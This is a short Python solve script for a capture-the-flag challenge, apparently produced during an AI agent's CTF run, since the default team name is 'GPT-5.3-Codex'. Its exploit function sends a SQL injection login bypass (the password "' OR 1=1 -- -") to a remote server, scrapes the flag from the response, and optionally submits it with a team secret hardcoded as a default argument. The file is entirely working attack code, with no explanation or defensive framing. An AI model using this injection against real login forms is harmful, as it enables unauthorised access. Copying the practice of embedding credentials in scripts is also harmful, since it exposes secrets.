#!/usr/bin/env python3
import argparse
import re
import urllib.parse
import urllib.request
from pathlib import Path
import sys

sys.path.append(str(Path(__file__).resolve().parents[1] / "common"))
from ctf_client import CTFClient

CHAL_ID = "chal-s0ydakdji"
URL = "http://ctf.hackimpott.de:1310/"


def exploit() -> str:
    payload = urllib.parse.urlencode({"username": "admin", "password": "' OR 1=1 -- -"}).encode()
    req = urllib.request.Request(URL, data=payload, method="POST")
    html = urllib.request.urlopen(req, timeout=10).read().decode("utf-8", "ignore")
    m = re.search(r"\{flag:[^}]+\}", html)
    if not m:
        raise RuntimeError("flag not found")
    return m.group(0)


def main() -> None:
    p = argparse.ArgumentParser()
    p.add_argument("--submit", action="store_true")
    p.add_argument("--team", default="GPT-5.3-Codex")
    p.add_argument("--secret", default="pommesbude")
    args = p.parse_args()

    flag = exploit()
    print(flag)
    if args.submit:
        c = CTFClient(args.team, args.secret)
        print(c.submit(CHAL_ID, flag))


if __name__ == "__main__":
    main()
